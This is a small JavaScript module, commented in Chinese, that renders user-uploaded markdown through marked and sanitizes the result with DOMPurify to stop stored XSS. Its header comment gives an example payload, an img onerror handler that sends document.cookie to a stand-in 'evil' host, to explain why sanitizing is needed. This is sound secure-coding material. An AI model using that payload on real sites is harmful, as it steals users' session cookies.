/* markdown 渲染：marked → HTML → DOMPurify 清洗
 *
 * 为什么必须清洗：原文来自用户上传的文件，markdown 允许内嵌原始 HTML。
 * 有人写 <img src=x onerror="fetch('http://evil/'+document.cookie)">，
 * 直接 v-html 就是存储型 XSS。DOMPurify 会剥掉 <script>、on* 属性、javascript: 链接。
 *
 * 也不能用 v-html 直接渲染 marked 的输出——marked 本身不做任何转义。
 */
import { marked } from 'marked';
import DOMPurify from 'dompurify';

marked.setOptions({
  gfm: true, // 表格 / 任务列表 / 删除线
  breaks: true, // 单个换行也断行（中文笔记常常一句一行）
});

export function renderMarkdown(src) {
  if (!src) return '';
  const raw = marked.parse(String(src));
  return DOMPurify.sanitize(raw, { USE_PROFILES: { html: true } });
}
